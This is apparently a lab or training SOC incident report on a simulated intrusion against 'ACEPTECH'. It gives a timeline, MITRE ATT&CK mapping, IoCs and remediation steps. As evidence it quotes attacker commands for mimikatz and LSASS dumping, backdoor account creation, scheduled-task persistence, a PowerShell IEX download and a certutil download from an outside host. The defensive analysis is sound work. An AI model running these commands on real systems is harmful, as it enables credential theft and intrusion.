# 06 - Full Attack Timeline, MITRE ATT&CK Mapping & Remediation

## 1. Executive Summary
On **March 15, 2024**, an external threat actor (`203.0.113.50`) executed a multi-stage intrusion against the `ACEPTECH` corporate network. Starting with a targeted brute-force attack against user `rthompson` on workstation `WIN-FIN-001` (`10.10.2.101`), the attacker progressed through **credential dumping**, **privilege escalation**, **dual persistence mechanisms**, **LOLBin tool staging**, and **internal lateral movement** (`10.10.2.103`). Hours later, a secondary **low-and-slow password spraying campaign** originated from the same `/24` external subnet (`203.0.113.77`) targeting 18 users across multiple departments.

---

## 2. End-to-End Attack Lifecycle Timeline (`2024-03-15`)

### Primary Intrusion Chain (`02:15 AM – 03:45 AM`)

| Phase | Timestamp | Event ID | Host / IP | Observed Activity |
| :--- | :--- | :--- | :--- | :--- |
| **01. Initial Access** | `02:15:00 – 02:35:48 AM` | `4625` | `WIN-FIN-001` (`203.0.113.50`) | **157 failed logon attempts** targeting `rthompson` at ~2-second intervals (Brute Force). |
| **01. Initial Access** | `02:37:14 – 02:37:18 AM` | `4624` | `WIN-FIN-001` (`203.0.113.50`) | **3 successful logons** confirming account compromise of `rthompson`. |
| **02. Credential Access** | `03:05:00 AM` | `4688` | `WIN-FIN-001` (`10.10.2.101`) | `cmd.exe` spawned `mimikatz.exe` (`sekurlsa::logonpasswords`) to harvest credentials from memory. |
| **02. Credential Access** | `03:08:00 AM` | `4688` | `WIN-FIN-001` (`10.10.2.101`) | `cmd.exe` spawned `procdump.exe` (`-ma lsass.exe lsass.dmp`) to dump LSASS process memory. |
| **03. Privilege Escalation** | `03:12:00 AM` | `4672` | `WIN-FIN-001` | Special privileges (`SeDebugPrivilege`, `SeTcbPrivilege`, `SeBackupPrivilege`) assigned to `rthompson`. |
| **03. Backdoor Creation** | `03:12:00 – 03:14:00 AM` | `4688` / `4720` | `WIN-FIN-001` | `net.exe` executed `net user hacker P@ssw0rd /add`, creating local backdoor account `hacker`. |
| **03. Privilege Escalation** | `03:14:00 – 03:16:00 AM` | `4688` / `4732` | `WIN-FIN-001` | `net localgroup administrators hacker /add` added `hacker` to the local `Administrators` group. |
| **04. Persistence** | `03:20:00 AM` | `4688` | `WIN-FIN-001` | `schtasks.exe` created scheduled task `"Updater"` to run `C:\malware.exe` every 5 minutes. |
| **04. Execution & Persistence** | `03:25:00 AM` | `4688` / `7045` | `WIN-FIN-001` (`203.0.113.50`) | `powershell.exe` downloaded `payload.ps1` via `IEX`; malicious service `WindowsUpdater` (`C:\Windows\Temp\malware.exe`) installed. |
| **05. C2 Tool Transfer** | `03:30:00 AM` | `4688` | `WIN-FIN-001` (`203.0.113.50`) | `certutil.exe` abused (`-urlcache -split -f`) to download `C:\tool.exe` from C2 server. |
| **05. Lateral Movement** | `03:45:00 AM` | `4688` | `WIN-FIN-001` -> `10.10.2.103` | `psexec.exe` executed `\\10.10.2.103 cmd.exe` to gain remote shell access on a secondary internal host. |

---

### Secondary / Follow-On Wave: Low-and-Slow Password Spraying (`10:05 AM – 10:13 AM`)

| Phase | Timestamp | Event ID | Source -> Target | Observed Activity |
| :--- | :--- | :--- | :--- | :--- |
| **Secondary Credential Access** | `10:05:00 – 10:13:30 AM` | `4625` | `203.0.113.77` -> `10.10.50.1` | Automated **Password Spraying** across **18 distinct users** (`WIN-HR-*`, `WIN-FIN-*`, `WIN-SALES-*`, `WIN-MKT-*`) at strict **30-second intervals** (`0xC000006A` - Bad Password) to evade lockout thresholds. |

* **Subnet Correlation:** The password spray source (`203.0.113.77`) belongs to the exact same `/24` external IP block as the primary intrusion C2 server (`203.0.113.50`), indicating a coordinated follow-on campaign by the same threat actor.

![Low and Slow Password Spraying](../screenshots/16-Event-ID-4625-Password-Spray.png)

---

## 3. MITRE ATT&CK Framework Mapping

| Tactic | Technique ID | Technique Name | Investigation Evidence |
| :--- | :--- | :--- | :--- |
| **Credential Access** | `T1110.001` | Brute Force: Password Guessing | 157 failed logons (`4625`) against `rthompson` from `203.0.113.50`. |
| **Credential Access** | `T1110.003` | Brute Force: Password Spraying | 18 failed logons (`4625`) across HR, Finance, Sales & Marketing at 30-sec intervals from `203.0.113.77`. |
| **Initial Access** | `T1078` | Valid Accounts | Successful logons (`4624`) into compromised `rthompson` account. |
| **Credential Access** | `T1003.001` | OS Credential Dumping: LSASS Memory | `mimikatz.exe` (`sekurlsa::logonpasswords`) & `procdump.exe` (`-ma lsass.exe lsass.dmp`). |
| **Persistence** | `T1136.001` | Create Account: Local Account | `net user hacker P@ssw0rd /add` (`Event ID 4720`). |
| **Privilege Escalation** | `T1098` | Account Manipulation | `net localgroup administrators hacker /add` (`Event ID 4732`). |
| **Persistence** | `T1053.005` | Scheduled Task/Job: Scheduled Task | `schtasks.exe /create /tn "Updater" /tr "C:\malware.exe" /sc minute /mo 5`. |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | `powershell.exe` `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113')`. |
| **Persistence** | `T1543.003` | Create or Modify System Process: Windows Service | Malicious `WindowsUpdater` service pointing to `C:\Windows\Temp\malware.exe` (`Event ID 7045`). |
| **Command & Control** | `T1105` | Ingress Tool Transfer | `certutil.exe -urlcache -split -f http://203.0.113.50/tool.exe C:\tool.exe`. |
| **Lateral Movement** | `T1021.002` | Remote Services: SMB/Windows Admin Shares | `psexec.exe \\10.10.2.103 cmd.exe` remote execution. |

---

## 4. Indicators of Compromise (IoCs)
* **Malicious External IPs:** `203.0.113.50` (Brute Force & C2 Server), `203.0.113.77` (Password Spray Source)
* **Compromised / Rogue Accounts:** `ACEPTECH\rthompson` (Compromised), `WIN-FIN-001\hacker` (Rogue Local Admin)
* **Affected Internal Hosts:** `WIN-FIN-001` (`10.10.2.101`), `10.10.2.103` (Lateral Movement Target)
* **Malicious Files & Artifacts:** `C:\malware.exe`, `C:\Windows\Temp\malware.exe`, `C:\tool.exe`, `lsass.dmp`, `payload.ps1`
* **Persistence Artifacts:** Scheduled Task `Updater`, Windows Service `WindowsUpdater`

---

## 5. SOC Containment & Remediation Recommendations
1. **Host Isolation:** Immediately network-isolate `WIN-FIN-001` (`10.10.2.101`) and `10.10.2.103` via EDR/firewall to halt lateral movement.
2. **Account Containment:** Disable the rogue `hacker` account, force a password reset and Kerberos TGT revocation for `rthompson`, and audit all accounts targeted in the `10:05 AM` password spray.
3. **Perimeter Blocking:** Block outbound and inbound traffic to `203.0.113.50`, `203.0.113.77`, and the `203.0.113.0/24` subnet at the perimeter firewall and proxy.
4. **Persistence Eradication:** Delete the `"Updater"` scheduled task (`schtasks /delete /tn "Updater" /f`), remove the `WindowsUpdater` service (`sc delete WindowsUpdater`), and quarantine `C:\malware.exe`, `C:\Windows\Temp\malware.exe`, `C:\tool.exe`, and `lsass.dmp`.
5. **Detection Engineering:** Implement Splunk correlation alerts for `4625` bursts followed by `4624`, `lsass.exe` memory access, `certutil.exe -urlcache` usage, and unauthorized `7045` service creations.
